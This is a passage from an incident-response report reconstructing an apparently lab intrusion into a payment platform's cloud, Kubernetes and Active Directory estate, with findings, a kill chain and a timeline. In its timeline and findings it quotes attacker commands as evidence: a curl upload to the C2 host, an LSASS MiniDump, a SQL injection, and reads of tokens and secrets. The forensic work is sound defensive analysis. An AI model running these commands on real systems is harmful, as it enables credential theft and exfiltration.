    `session-signing.json`) were zipped/collected into `C:\Temp\artex_stage` and `C:\Temp\i267\loot`.
  - **Dominant benign egress:** `es.agentic-ir.com`→`191.215.36.104` (Elastic/SOC), Defender EDR,
    Microsoft/bing endpoints. `[EVID-080][EVID-081][EVID-082][EVID-083][EVID-084][EVID-085][EVID-086]`
- **Evidence:** `evidence/iis_webshell.jsonl`; `logs-iis.access-mizan.window.jsonl`;
  `logs-mizan_egress.proxy-mizan.window.jsonl`; `evidence/auditd_attacker_cmds.txt`;
  `logs-k8s.audit-mizan.window.jsonl`; `evidence/appgw_bytes.txt`; `evidence/iis_attacker_bytes.txt`;
  `evidence/exfil_bytes_reconciliation.txt`.
- **Timeline:** 20:34:04 NTDS.dit download; 19:53–20:29 C2 egress; 23:59 k8s secret staging.
- **Impact:** Confirmed exfiltration of the domain database (**100,663,296 B** transferred),
  domain credential hives, and all payment-service Kubernetes secrets.
- **Limitations:** Whether every staged archive actually egressed is not fully provable — the edge shows
  ~179 MiB served, dominated by `f.ASHX`; the wire attributes 148,482,215 B (~141.6 MiB) to attacker
  `f.ASHX` responses (a subset of the edge total; C-08/NF-08, NF-09).

#### F16 — Exfiltration staging reconstructed from MFT/USN (file-creation timeline)
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:** The NTFS `$MFT` and `$UsnJrnl` give a per-host on-disk staging timeline:

| Host | Staging path | Files | Window (UTC) | Meaning |
|------|--------------|-------|--------------|---------|
| web01 | `…\uploads\kyc\CUS-777777\` | 4,983 | 12-06 19:36 → 23:57 | web-shell drop dir + stolen-file upload staging |
| web01 | `C:\Temp\artex_stage\` | 198 | 12-06 20:11 → 20:16 | `CorpData\*`, `Records\*` corporate-data staging |
| web01 | `C:\Temp\treasury\Settlements\` | 1,919 | 12-04 → 12-06 20:30 | copy of the settlement/batch data |
| fs01 | `C:\Temp\i267\` | 1,517 | 12-06 23:47 → 23:58 | `i267` loot drop (incl. `ropc.json`) |
| fs01 | `C:\CorpData\Treasury\Settlements\` | 467 | 12-04 → 12-07 03:05 | authoritative settlement source |
| **ws02** | `C:\Temp\loot\` | **33,044** | 12-05 07:12 → 12-06 23:23 | largest per-user browser/DPAPI loot set |
| ws01 | `C:\Temp\push\` | 3,286 | 12-06 22:48 → 22:52 | `i237_ws01__*` browser-profile push |
| ws03 | `C:\Temp\loot\` | 436 | 12-05 → 12-06 23:25 | loot staging |
| ws04/05/06/07 | `C:\Temp\push2\` | 139–252 | 12-06 22:51 → 22:52 | `i230_*` push |
| dc01 | `C:\Temp\artx\`, `C:\Temp\ad.pem` | 84 / 20 | 12-06 20:25 → 21:05 | NTDS/PKINIT tooling + cert |
| dc01 | `C:\Windows\Temp\artex_esc1_marker{,2}.txt` | 14 | 12-06 20:54 → 20:57 | operator success markers (ESC1) |
| ca01 | `C:\Temp\adm.kirbi` | 5 | 12-06 21:09 | Kerberos ticket extracted after ESC1/PKINIT |

  `[EVID-160][EVID-161]`
- **Evidence:** `evidence/windows_file_timeline.txt`; `evidence/windows_attacker_paths.txt`.
- **Impact:** Pins exfiltration staging to 2026-12-06 19:36 → 23:58, with the settlement data as the
  crown-jewel target and the `i230/i237/i267` per-user loot as the credential haul.
- **Limitations:** MFT timestamps are SI `Created0x10`; they date file creation, not necessarily upload.

### 4.9 Detection, Endpoint Visibility, and Persistence

#### F9 — Detection coverage and incident timeline
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:** Alert volume by rule (`security-alerts.ndjson`, `kibana.alert.rule.name`):
  egress-destination 504, k8s-egress 151, egress01-tamper 104, PKINIT 46, ADCS-tooling 41, own-public-IP
  40, linux-cloud-auth 29, reserved-signins 13, ESC1-template-request 13, ESC1-san-mismatch 12, ESC1-chain
  3, template-change 2 (plus smaller) — 965 alerts / 16 rule IDs. These are the SIEM's detection rules,
  all keyed to the documented attack window. Detections **did fire** on AD CS ESC1, PKINIT, DCSync-adjacent,
  RunCommand, egress and k8s secret access. **Coverage gaps observed in the 16 ELK rules:** no dedicated
  upload/web-shell rule, no Azure Run Command rule, no PostgreSQL `COPY … FROM PROGRAM` rule, no kubelet
  `10250 /run` rule, no kubeconfig/SA-token rule. **Detection ≠ prevention:** across the full MDE window
  every detection carried `detectionStatus=Detected` and `action=null` — **zero** `Blocked`/`Quarantined`/
  `Remediated` events — the actor achieved every objective. `[EVID-090][EVID-091]`
- **Evidence:** `ELK Logs/…/security-alerts.ndjson`; `evidence/security_pass_summary.txt`; `derived/discovery.json`.
- **Impact:** The gap is **detection engineering in the SIEM + response enablement**, not endpoint visibility.
- **Limitations:** The lab rule set is not the organisation's production rule set; coverage is assessed
  only against the 16 rules present in this dataset.

#### F13 — Microsoft Defender for Endpoint — detections, tooling, and (absent) blocks
- **Assessment:** CONFIRMED. **Confidence:** HIGH.
- **Technical analysis:** The lab's 965 ELK alerts (16 rules) named none of the initial-access,
  RunCommand, DB-RCE or web-shell activity. MDE **did** detect every one of those stages on the endpoint:
  **239 unique window detections** (from ~145 k raw detection events). The visible corpus is
  **`Detected` only** — `detectionStatus ∈ {Detected 124,124 / None 21,266}` across 145,390 in-window
  docs, **`action=null` for every row, no `Blocked`/`Quarantined`/`Remediated`** — detection without
  prevention. Named tools/stages MDE caught (absent from the 16 lab rules): *Azure RunScript used to
  deploy malicious code*; *Suspicious RunCommandExtension.exe behavior detected*; *Suspicious shell
  execution from database service* (Postgres RCE); *Possible web shell file and post-exploitation
  activity*; *Possible web server post-exploitation activity*; *Remote exfiltration activity*;
  *Suspicious ADCS hack tool / 'Ravartar' (Certify)*; *Rubeus kerberoasting tool / 'Kekeo'*; *Mimikatz
  credential theft tool*; *Suspicious credential dump from NTDS.dit / Ntdsutil collecting AD
  information*; *Suspicious access to LSASS service*; *Credential Dumping Via Esentutl*; *Possible theft
  of passwords and other sensitive web browser information*; the **potato** family (GodPotato/JuicyPotato/
  EfsPotato/SpoofPrnt); *Possible ongoing hands-on-keyboard activity (Cobalt Strike)*; *Suspicious LDAP
  query / AD reconnaissance*; *Defender detection bypass*; *Suspicious process executed by a network
  service*. `[EVID-130][EVID-131][EVID-132][EVID-133]`
- **Evidence:** `evidence/mde_detections.jsonl`; `evidence/mde_detections.summary.txt`;
  `evidence/mde_highlights.txt`; `evidence/mde_status_analysis.txt`;
  `logs-microsoft_defender_endpoint.log`.
- **Impact:** Endpoint visibility was strong; the failure was **response enablement** — nothing blocked.
- **Limitations:** MDE feed `@timestamp` is ingest time (~2026-12-07T12:xx); true event time is
  `event.created`/`process.start`.

#### F17 — Defender detected dc01 tooling — and did not act (on-host proof)
- **Assessment:** CONFIRMED (directly observed). **Confidence:** HIGH.
- **Technical analysis:** **2026-12-06T20:57:09.507** `SDN:Issuing SDN query for \\?\C:\Temp\Rubeus.exe`;
  **20:57:12.180** `… \C:\Temp\mk.exe`; **Threat classification present:** `HackTool:Win32/Mimikatz!pz`
  for the `mk.exe` resource, alongside `Resource Path` entries for `C:\Temp\{Rubeus.exe,Certify.exe,mk.exe,ad.pem}`
  and the `artex_esc1_marker` files; **21:00:52.801 / 21:00:59.306** further SDN queries for
  `C:\Temp\Certify.exe` and `C:\Temp\Rubeus.exe`. **ASR was in Audit, not Block:** the "Block credential
  stealing from lsass.exe" rule loads with `State=2`/`Action: AUDIT`; every `ASR Notification` in the
  window is `Action: AUDIT … Persisted: y`. `MPDetection-*.log` contains only service-start/version lines
  — **no quarantine, `Threat:0,0,0`**. `[EVID-170][EVID-171]`
- **Evidence:** `evidence/dc01_defender_mplog.txt`; `evidence/windows_registry_defender.txt`.
- **Impact:** The on-host counterpart to F13 — signature-identified Mimikatz on the DC, no action taken.
- **Limitations:** dc01 `.evtx` was not collected; the MPLog is the authoritative on-host Defender record.

#### F19 — No on-host persistence; no attacker listener — "smash-and-grab" via cloud re-entry
- **Assessment:** CONFIRMED (evidence of absence within scope). **Confidence:** HIGH.
- **Technical analysis:** Across all 11 hosts: **no service** with a non-default binary path (`C:\Temp`,
  `C:\inetpub`, `ProgramData`, `Users`) was found (251 services on dc01 alone, all standard); the only
  non-Microsoft scheduled tasks are the legitimate `\MizanChain\*` app tasks and the reviewed
  `\Microsoft\Windows\License Manager\TempSignedLicenseExchange` (created at provisioning) — **no
  attacker task**; no attacker `Run`/`RunOnce` value referencing attacker paths; `netstat` shows only
  standard listeners (no attacker C2 listener); `DNSCache` contains no `artex.agenticir.si` resolution
  (the C2 was reached through the egress proxy, so hosts never resolved it directly). `[EVID-190][EVID-192]`
- **Evidence:** `evidence/windows_registry_persistence.txt`; `evidence/windows_kape_results.txt`;
  `evidence/windows_amcache.txt`.
- **Impact:** Remediation **cannot rely on host IOC sweeps alone** — the Azure/Entra identities and the
  Run Command channel must be revoked.
- **Limitations:** Absence is asserted only within the collected artefacts; the only durable foothold is
  the k8s image (F22).

#### F27 — Defender XDR corroboration and cloud detection posture
- **Assessment:** CONFIRMED (corroborated). **Confidence:** HIGH.
- **Technical analysis:** C2 network egress (`DeviceNetworkEvents`): `lnx01`→`37.27.52.19` (ports
  8899/80/443/8080, `curl`) at 19:52–20:03; **`web01`→`artex.agenticir.si` at 20:11 and 20:29**;
  `k8s02`→C2 (`python3.12`) 19:57. Later `191.215.36.104`/`es.agentic-ir.com` hits from
  `elastic-otel-collector.exe` (02:11–03:20) are the benign IR/Elastic collector. **Lateral movement**
  (`DeviceLogonEvents`): `svc_settle` and `adm.r.cruz` Network/Batch logons to dc01/fs01/ca01/web01 (e.g.
  `svc_settle@corp` from `10.10.1.20` to dc01/fs01 at 19:39:35), plus `adm.r.cruz` RemoteInteractive into
  web01 (19:29) and fs01 (20:39). **Directory recon** (`IdentityQueryEvents`): `svc_settle`/`adm.r.cruz`
  ran LDAP `AllObjects/AllComputers/AllAccounts/AllGroups/AllUsers` queries against dc01 (19:23–20:44).
  **Tooling & uploads** (`DeviceFileEvents`): web-shell file writes into `C:\inetpub\mizanpay\uploads\kyc\CUS-777777\`
  and the `__PSScriptPolicyTest_*` markers on web01. **Registry** (`DeviceRegistryEvents`): attack-window
  registry writes are services/`ntoskrnl`/`networkwatcheragent` noise only — no attacker persistence.
  **Detection posture:** consistent with F9/F13 — detections without blocks. `[EVID-270][EVID-271]`
- **Evidence:** `Azure Logs/defender-xdr/hunting/*.jsonl` (28 tables); `evidence/azure_defender_xdr.txt`;
  `evidence/azure_uploads_tools_dfe.txt`.
- **Impact:** Independent cloud-source corroboration of the same campaign, with the same "detected, not
  blocked" posture.
- **Limitations:** Defender XDR hunting starts 2026-12-05; Sentinel alert tables (`SecurityAlert`) are
  not in the release.

#### F0 / F10 / F28 — Framing, scope and cloud roll-ups
- **Assessment:** CONFIRMED (roll-up findings). **Confidence:** HIGH.
- F0 (incident framing), F10 (scope/impact summary) and F28 (cloud scope/impact/ATT&CK/negatives) are
  roll-up findings; their content is distributed into §1, §3, §5, §8, §9 and §12 rather than repeated as
  standalone findings. Key elements: attack window 2026-12-06T18:46Z → 2026-12-07T00:05Z; external C2
  `37.27.52.19`/`artex.agenticir.si`; secondary operator `135.116.68.125`; benign IR endpoint
  `31.97.59.174`/`velociraptor-client.agenticir.si`. Notable cloud negatives: no M365 exfiltration (F26);
  no attacker on-host persistence in cloud-derived registry telemetry (F27/F19); Sentinel/Defender alert
  output absent from the release (recorded as a gap); raw VNet flow-logs not collected.
  `[EVID-270][EVID-100]`

### 4.10 Additional evidence planes — network, memory, disk and cross-source correlation

The additional phase added three independent evidence planes (**network PCAPs**, **memory images**,
**full-disk images**) and a **cross-source correlation** layer, and reconciled them against the prior
findings (F0–F28). This subsection summarises what the new planes **change or materially strengthen**;
the exhaustive per-finding register (NF-01…NF-16, MF-01…MF-22, DF-01…DF-57) and the correlation matrix
(C-01…C-35, D-01…D-10) are consolidated in **Appendix F**, and preserved in full under
`network_forensics/`, `memory_forensics/`, `disk_forensics/` and `correlation/`.

| # | New finding (ID) | What it changes | Key evidence |
|---|---|---|---|
| 1 | **Local DCSync succeeded on dc01** (`krbtgt` + `adm.r.cruz`, 20:56Z) while **remote** DCSync failed (RPC 1825) (DF-48, DF-23, DF-43; C-28, C-09; D-09) | Qualifies the prior blanket "DCSync refused/failed": the DC's secrets were obtained **locally as SYSTEM** — **`krbtgt` reset is mandatory** | `dc01_host_summary.txt`; `C:\Temp\rep.txt` `[EVID-388]` |
| 2 | **Hybrid-identity abuse executed** — the pre-installed AAD Connect Provisioning Agent was *controlled* (restart 23:02:47Z) and a **new Entra app credential** added (23:24:43Z) (DF-53; C-30→C-33; D-10) | Advances the dc01 *probe* to a proven *effect*; the agent is environment, the control is attacker | `fs01_hybrid_identity_notes_redacted.txt` `[EVID-393]` |
| 3 | **fs01 second, independent Azure RunCommand pivot** (SYSTEM, Status 65–202, 21:20:51Z–00:00:49Z) (DF-51; C-31) | A second cloud-control entry point, separate from the dc01/ca01 channel | `fs01_runcommand_playbook_redacted.txt` `[EVID-391]` |
| 4 | **Objective realised end-to-end:** `loot.zip` **2,462,555 B** uploaded 23:55:46Z (191 files, 91 `SETTLE-*`) (DF-52; C-32) | Closes the collection→exfil loop for the Treasury/Finance/HR/IT data | `fs01_host_summary.txt`; `C:\Temp\i267\loot.zip` `[EVID-392]` |
| 5 | **Interactive RDP side-session** ws01→fs01 as `adm.r.cruz` (20:39:17Z; 3 sources) (DF-56; MF-22; C-35) | Adds hands-on-keyboard RDP to the lateral-movement record | `TS-*.evtx`; `Security.evtx` 4624 type-10 `[EVID-396]` |
| 6 | **CA-side ESC1 weaponisation proven** — cert for `adm.r.cruz@corp…` (~21:02Z) → Rubeus pass-the-ticket on ca01 (DF-42/DF-44; C-26) | Moves ESC1→DA from inference to a host-side cert-to-TGT record | `ca01_host_summary.txt`; `MizanChain-Root-CA.edb` `[EVID-384]` |
| 7 | **DC-loot mechanism proven** — the attacker-created `net share artx` (Everyone, READ) is the exact UNC target `f.ASHX` pulled (DF-46; C-29) | Explains how NTDS/hives left the DC | `dc01_host_summary.txt` `[EVID-386]` |
| 8 | **Egress verdict layer** — C2 `37.27.52.19` is **allow-listed** (C2 = allow) while AppGW/recon egress is **denied 403** (DF-37/DF-38; C-17/C-18; D-03/D-04) | Explains the unanswered SYN-ACKs (attacker not listening, not blocked); corrects `20.240.246.0` to the App Gateway | `/etc/mizan-egress/allow-ip.txt`; `haproxy.log` `[EVID-383]` |
| 9 | **Second cluster-admin path** via kubelet `/logs/` traversal → `k3s.yaml` (DF-14); **Treasury share name learned from ca01** (`net view`, 23:08–23:11Z) (DF-43; C-27) | Adds a credential path and a discovery step | `s1.sh`/`s2.sh`; `ca01_runcommand_playbook_redacted.txt` `[EVID-385]` |
| 10 | **Fleet credential harvesting host-side** — ws02 Defender engine log dates mimikatz `sekurlsa`/`tickets` + `comsvcs.dll MiniDump` → `lsass.dmp` (22:09–23:25Z) (MF-19; C-25) | Confirms the fleet-wide LSASS theft on-host | `ws0{2..7}_mem_strings_*.txt` `[EVID-352]` |

**Correlation outcome.** 29 of 35 C-rows are **corroborated** (including two corroborated negatives —
C-22/C-23), 4 are **partially-corroborated** (C-13, C-20, C-30, C-34), 1 is **single-source** (C-21) and
1 is **contradicted** (C-24, the `cloudadmin` ROPC — see §4.5/§12.3). The new planes introduced **no new
contradiction**; the full matrix is in Appendix F.4 `[EVID-420][EVID-421]`.

**Anti-misattribution.** The new planes explicitly exclude lab/IR artefacts from the attacker set
(`mzc-*`/`MZC-*` tooling, Velociraptor, the `57.150.59.97` Azure Blob, `*.agentic-ir.com` telemetry, the
per-host capture spools, `MizanChain` tasks/`ProgramData`, `winpmem`, Defender signature text, the
pre-installed Provisioning-Agent binaries, and `20.240.246.0` = App Gateway). See Appendix F.5.

---

## 5. Attack Chain Reconstruction

The following kill-chain is reconstructed from the correlated evidence and is corroborated at every
stage across at least two independent sources.

```
Internet (37.27.52.19 / artex.agenticir.si)
  |  T1190 SQLi  /Track.aspx?ref=  ->  MizanPay API  ->  PostgreSQL COPY FROM PROGRAM
  v
lnx01 (10.10.1.30) — code exec as `postgres`
  |  T1613/T1609 kubelet API 10.10.3.11:10250 /run  ->  exec into pods; steal SA tokens
  |  read /opt/mizan-deploy/kubeconfig  ->  payments/deployer SA  ->  dump 9 payment secrets
  |  read settlement-ad  ->  svc_settle credential
  v
AD (dc01 10.10.1.10 / ca01 10.10.1.25)
  |  T1649 ADCS ESC1 (MizanVPNUser) -> cert for CN=adm.r.cruz   [CA-side issuance proven: DF-42/DF-44]
  |  T1550.003 PKINIT/pass-the-ticket -> T1003.006 DCSync (krbtgt)
  |     - remote DCSync from web01/ca01 FAILED (RPC 1825)                     [DF-23/DF-43; C-09]
  |     - local SYSTEM DCSync on dc01 SUCCEEDED (krbtgt + adm.r.cruz, 20:56Z)  [DF-48; C-28; D-09]
  |  T1003.001/.002/.003 LSASS/SAM/NTDS; loot exposed via `net share artx` (Everyone,READ) [DF-46; C-29]
  v
web01 (10.10.1.20) — KYC upload web shell (f/put/sh.ASHX)
  |  T1552.001 findstr "MizanPay-Deploy"  ->  SP secret
  v
Azure / Entra
  |  T1651 Run Command x1,646 (SYSTEM on FS01/WEB01/DC01/WS02/...) — fleet-wide collection
  |       `- two-stage loader: scriptNN.ps1 -> C:\Temp\job.ps1; browser/DPAPI theft on ws01-ws07
  |       `- SECOND independent pivot on fs01 (Status 65-202, 21:20Z-00:00Z)   [DF-51; C-31]
  |  T1021.001 RDP side-session ws01 -> fs01 as adm.r.cruz (20:39Z)           [DF-56; MF-22; C-35]
  |  T1068 potato tools (GodPotato/JuicyPotato/EfsPotato) on web01; T1003 via mk/Certify/Rubeus
  |  T1098.003 GA escalation (Helpdesk Temp, Renzon Cruz (admin)); T1098.001 app backdoor
  |  T1556 hybrid-identity abuse EXECUTED: Provisioning Agent restarted + new app credential (23:24Z) [DF-53; C-33]
  v
Exfiltration (T1041/T1567): ~179 MiB served at edge (141.6 MiB measured on the wire, NF-09);
  NTDS.dit 100,663,296 B via f.ASHX; k8s secrets via base64 staging on lnx01; C2 upload API (script3);
  Treasury/Finance/HR/IT loot.zip 2,462,555 B uploaded 23:55:46Z                   [DF-52; C-32]
  +  Persistence (T1525/T1195.002): poisoned production image settlement-engine:1.4.0
```

**Narrative.** The operator's first observed in-window action is a RunCommand (`script3`) at 18:00:13
uploading a probe file to the C2's workspace-upload API — evidence that the Azure management plane was
already in use before the "official" window opened at 18:46. SQL injection at 19:13 reached PostgreSQL
`COPY FROM PROGRAM`, giving code execution as `postgres` on lnx01. Within two minutes the actor scanned
the kubelet port, exec'd into pods via `/run`, and began harvesting service-account tokens and the
`settlement-ad` secret (which yielded `svc_settle`). LDAP recon against dc01 followed, then the web shell
on web01 hunted and found the `MizanPay-Deploy` SP secret (`findstr`, 19:40:30), unlocking fleet-wide
RunCommand at 19:43:33. Using `svc_settle`, the actor obtained an **AD CS ESC1** certificate for an
arbitrary subject (`CN=adm.r.cruz`) at 20:33:29 (the CA-side issuance and the subsequent Rubeus
pass-the-ticket are now proven on ca01, DF-42/DF-44), and performed **PKINIT** at 21:03. **DCSync was
host-scoped:** the *remote* attempts from web01 and ca01 **failed** (RPC 1825), but a **local
SYSTEM-context DCSync on dc01 succeeded** at 20:56 (obtaining `krbtgt` and `adm.r.cruz`) — the domain
secrets were taken by both `ntds.dit` and in-place replication (D-09). In parallel, the RunCommand
channel dumped dc01's hives/LSASS/NTDS at 20:25, exposed them on the attacker-created `artx` share, and
the web shell exfiltrated **NTDS.dit (100,663,296 B) at 20:34:04**. A **second, independent RunCommand
pivot** then drove fs01 (21:20–00:00), where an interactive **RDP side-session** as `adm.r.cruz` (20:39)
and the **hybrid-identity** abuse (Provisioning Agent restart + a new Entra app credential, 23:24) were
recorded. With `adm.r.cruz`, the actor escalated in Entra (GA grants outside PIM at 23:01:36 and
23:22:58), backdoored two applications, and read Key Vault secrets that authorized a six-blob backup pull
at 20:00. The Treasury/Finance/HR/IT shares were harvested into **`loot.zip` (2,462,555 B), uploaded
23:55:46** — the business objective realised end-to-end. Finally, at 23:34–23:38, the actor poisoned the
production Kubernetes payments image — the one durable foothold.

**Where the chain is weakest in evidence (stated, not hidden):** the exact first accepted upload that
yielded interactive execution (F1 limitation); the parsed content of the dumped `.txt`/`.dmp` files
(credential values are not reproduced); the unresolved outcome of the dc01 `AZUREADSSOACC$`/AADInternals
probe (C-30; `script51.ps1` was still executing at capture); the attribution of the `/admin/Default.aspx`
HTTP-200 burst (possibly an App-Gateway health probe or lab load generator); and the documented scope skip
on the ws01–ws07 disks. The network, memory and disk planes **resolved** several previously-open items
(NTDS.dit size; the CA-side ESC1 issuance; the `artx`-share loot mechanism).

---

## 6. Master Incident Timeline

All timestamps are **UTC**. "Original timestamp" is the source-record timestamp; where a source exposes
only an ingest time (e.g. MDE), the original event time (`event.created`/`process.start`) is given.
Columns: **Event ID** (report-local timeline row id) · **Timestamp (UTC)** · **Original Timestamp** ·
**Event** · **Source** · **Host** · **Identity** · **Source IP** · **Destination** · **Evidence
Reference** · **Assessment** · **Confidence**. Rows marked **[RC]** are recovered Azure RunCommand script
bodies (4104); **[MDE]** are Defender for Endpoint detections; **[HOST]** are on-disk triage artefacts;
**[AZ]** are Azure/Entra/M365 cloud sources.

| Event ID | Timestamp (UTC) | Original Timestamp | Event | Source | Host | Identity | Source IP | Destination | Evidence | Assessment | Conf. |
|---|---|---|---|---|---|---|---|---|---|---|---|
| T-001 | 12-04 23:49:09 | same | Provisioning `New-ADUser Helpdesk Temp` (password written in cleartext to AD `Description`) | `logs-mizan_dc.powershell_classic` | dc01 | provisioning | — | dc01 | [EVID-100] | Directly observed | High |
| T-002 | 12-06 17:28:58 | same | Entra provisioning syncs the cleartext `Description` attribute | `logs-azure.provisioning` | Entra | provisioning | — | Entra | [EVID-100] | Directly observed | High |
| T-003 | 12-06 18:00:13 | same | **[RC]** `script3.ps1` — `curl POST …/api/workspace/upload?path=tasks/13/i172/exfil` (first attacker RunCommand; C2 upload channel) | `logs-windows.powershell_operational` 4104 | dc01/fs01/web01 | SYSTEM | 5.30.164.213 (legit) / SP | `artex.agenticir.si` | [EVID-051] | Directly observed | High |
| T-004 | 12-06 18:01–18:08 | same | **[RC]** `script4–12.ps1` AD Connect/SCIM recon (TrustSettings, SCIM MSI, MSI-table dump) | 4104 | dc01/fs01/web01 | SYSTEM | — | local | [EVID-051] | Directly observed | High |
| T-005 | 12-06 18:12 | same | **[RC]** `script29/30.ps1` LDAP `DirectorySearcher` dump (reads `helpdesk.temp` cleartext password) | 4104 | all 8 hosts | SYSTEM | — | dc01 | [EVID-051][EVID-055] | Directly observed | High |
| T-006 | 12-06 18:27 | same | **[RC]** `script14.ps1` base64 `pth.bat` pass-the-hash test (marker on dc01 C$) | 4104 | dc01/fs01/web01 | SYSTEM | — | dc01 | [EVID-051][EVID-055] | Directly observed | High |
| T-007 | 12-06 18:30:12 | same | KYC upload `t.aspx` from lnx01, `curl/8.5.0` → rejected (pre-cursor probe) | `logs-mizanpay.upload` | lnx01 | — | 10.10.1.30 | AppGW | [EVID-012] | Directly observed | High |
| T-008 | 12-06 18:46 | — | Attack window opens (documented scope) | `Azure Logs/README.md` | — | — | — | — | [EVID-100] | Documented | High |
| T-009 | 12-06 19:00–19:20 | same | **[AZ]** WAF storm: 112,185 rule hits from C2; peak ≈44,000/min; `SQLI.conf`/`RCE.conf` | `AGWFirewallLogs.jsonl` | appgw-mizan | — | 37.27.52.19 | web01 | [EVID-016][EVID-230] | Directly observed | High |
| T-010 | 12-06 19:02:59–19:03:19 | same | **[AZ]** SQLi `UPDATE admin_users SET role='admin' WHERE username='support'` | `AGWFirewallLogs.jsonl` L1136/1145/1147 | appgw-mizan | — | 37.27.52.19 | web01 | [EVID-016] | Directly observed | High |
| T-011 | 12-06 19:03:19–19:21:26 | same | 84,668 requests to `/admin/Default.aspx` (HTTP 200) — admin path brute-force | `logs-azure.application_gateway` | appgw-mizan | — | 37.27.52.19 | web01 | [EVID-010] | Directly observed | High |
| T-012 | 12-06 19:13:03 | same | Port-scan `10.10.3.1–11:10250` (kubelet), 508 `nc` checks (as `postgres`) | `logs-auditd.log` | lnx01 | postgres | 10.10.1.30 | k8s nodes | [EVID-031] | Directly observed | High |
| T-013 | 12-06 19:13:33–19:26:49 | same | SQLi via `/Track.aspx?ref=` → `UNION SELECT … FROM artex_out` (1,588 distinct payloads) | `logs-azure.application_gateway`; `logs-mizanpay.api` | appgw/api | — | 37.27.52.19 | mizanpay-api | [EVID-011] | Directly observed | High |
| T-014 | 12-06 19:14:17–19:14:20 | same | `find /opt/mizan-deploy`; **`cat /opt/mizan-deploy/kubeconfig`** | `logs-auditd.log` L2250626 | lnx01 | postgres | 10.10.1.30 | local | [EVID-032] | Directly observed | High |
| T-015 | 12-06 19:14:25–19:14:45 | same | Kubelet `/run` exec into pods (`kyc-docs?cmd=id`, `settlement-engine?cmd=id; ls -la /keys`, `mizanpay-api?cmd=env`) | `logs-auditd.log` | lnx01 → k8s02 | postgres | 10.10.1.30 | 10.10.3.11:10250 | [EVID-031] | Directly observed | High |
| T-016 | 12-06 19:14:58–19:20:02 | same | `payments/deployer` SA reads payments secrets; **`deployer-token` 19:18:59.550**; cross-ns → 403 | `logs-k8s.audit` | k8s01/02 | payments/deployer | 10.10.1.30 | k8s API | [EVID-033][EVID-036] | Directly observed | High |
| T-017 | 12-06 19:15:34 / 19:15:52 / 19:17:24 | same | `cat /var/run/secrets/kubernetes.io/serviceaccount/token` from `mizanpay-api`/`kyc-docs` (SA token theft) | `logs-auditd.log` | lnx01 → k8s02 | postgres | 10.10.1.30 | 10.10.3.11:10250 | [EVID-034] | Directly observed | High |
| T-018 | 12-06 19:22:59 | event.created ~19:23 | **[MDE]** *Suspicious process executed by a network service* — `sh -c 'base64 -d /tmp/ld.b64 > /tmp/ld.py'` | `logs-microsoft_defender_endpoint.log` | lnx01 | postgres | — | local | [EVID-130][EVID-270] | Directly observed | High |
| T-019 | 12-06 19:23:35 | same | **[AZ]** Entra password spray from C2 (`curl/7.88.1`): `e.costa` 99×`50126` → `50053` (locked) | `EntraIdSignInEvents.jsonl` L10411 | Entra | e.costa + others | 37.27.52.19 | Entra | [EVID-253] | Directly observed | High |
| T-020 | 12-06 19:24:17 | same | `python3 /tmp/ld.py 10.10.1.10:636` LDAP dump; Postgres `COPY … FROM PROGRAM` bind as `MIZAN\helpdesk.temp` | `logs-auditd.log`; `logs-iis.access` | lnx01 → dc01 | postgres / helpdesk.temp | 10.10.1.30 | dc01:636 | [EVID-035] | Directly observed | High |
| T-021 | 12-06 19:25:47 / 20:15:01 | same | Kubelet `/run` `settlement-engine` pod `cmd=sh -c cat /keys/*; echo ===ENV; env` (reads `settlement-ad`) | `logs-auditd.log` | lnx01 → k8s02 | postgres | 10.10.1.30 | 10.10.3.11:10250 | [EVID-036] | Directly observed | High |
| T-022 | 12-06 19:35–19:44 | same | **[AZ]** tool/web-shell uploads w/ SHA-256 (`x/y/r/g/s/e/sh/put.ASHX`, `mk.exe`, `pp.exe`, `gp/sp/jp.exe`) | `MizanUpload_CL.jsonl` | web01 | — | 37.27.52.19 | web01 | [EVID-015][EVID-230] | Directly observed | High |
| T-023 | 12-06 19:39:35–19:40:39 | same | `svc_settle` explicit logons from `MizanPay` (web01) to dc01/fs01/ca01 | `security_4648_explicit.jsonl` | web01 → dc01/fs01/ca01 | svc_settle | 10.10.1.20 | dc01/fs01/ca01 | [EVID-022] | Directly observed | High |
| T-024 | 12-06 19:39:46 | same | **[AZ]** Key Vault `SecretGet app-mizanpay-db` (appid `679f75ab` = web01 MI) | `AzureDiagnostics.jsonl` L127303-127305 | KV | web01 MI | 135.116.68.125 | KV | [EVID-260][EVID-263] | Directly observed | High |
| T-025 | 12-06 19:40:30 | same | **`findstr "MizanPay-Deploy" C:\inetpub\*.config …`** — SP-secret discovery (parent `w3wp.exe`) | `logs-system.security` L1146516/1146518 | web01 | MizanPay | — | local | [EVID-052] | Directly observed | High |
| T-026 | 12-06 19:40:56 | same | `cmd /c whoami /groups & net localgroup Administrators & dir C:\Temp & where mimikatz.exe` | `sysmon_attacker_procs.jsonl` | web01 | MizanPay | — | local | [EVID-020] | Directly observed | High |
| T-027 | 12-06 19:41:06 | same | `net use \\web01\C$ /user:MIZAN\svc_settle …` (credential reuse) | `sysmon_attacker_procs.jsonl` | web01 | MizanPay | — | web01 | [EVID-020] | Directly observed | High |
| T-028 | 12-06 19:41:09 | same | `rundll32 comsvcs.dll, MiniDump 960 C:\Temp\l.dmp full` (LSASS dump attempt) | `sysmon_attacker_procs.jsonl` | web01 | MizanPay | — | local | [EVID-020] | Directly observed | High |
| T-029 | 12-06 19:41–20:37 | event.created in-window | **[MDE]** GodPotato/JuicyPotato/EfsPotato/SpoofPrnt on web01; *Possible ongoing hands-on-keyboard (Cobalt Strike)* | `logs-microsoft_defender_endpoint.log` | web01 | SYSTEM/MizanPay | — | local | [EVID-130] | Directly observed | High |
| T-030 | 12-06 19:42:02 | same | First ARM sign-in by `MizanPay-Deploy` SP | `logs-azure.signinlogs` | Azure | SP 782c556c | — | ARM | [EVID-050] | Directly observed | High |
| T-031 | 12-06 19:43:33 | same | **First `RUNCOMMAND/ACTION`** by `MizanPay-Deploy` SP | `logs-azure.activitylogs`; `AzureActivity.jsonl` L425 | web01 | SP 782c556c | 37.27.52.19 | web01 | [EVID-050][EVID-240] | Directly observed | High |
| T-032 | 12-06 19:43–20:00 | event.created in-window | **[MDE]** *Azure RunScript used to deploy malicious code*; *Suspicious RunCommandExtension.exe behavior detected* | `logs-microsoft_defender_endpoint.log` | web01/dc01/ca01 | SYSTEM | — | local | [EVID-130] | Directly observed | High |
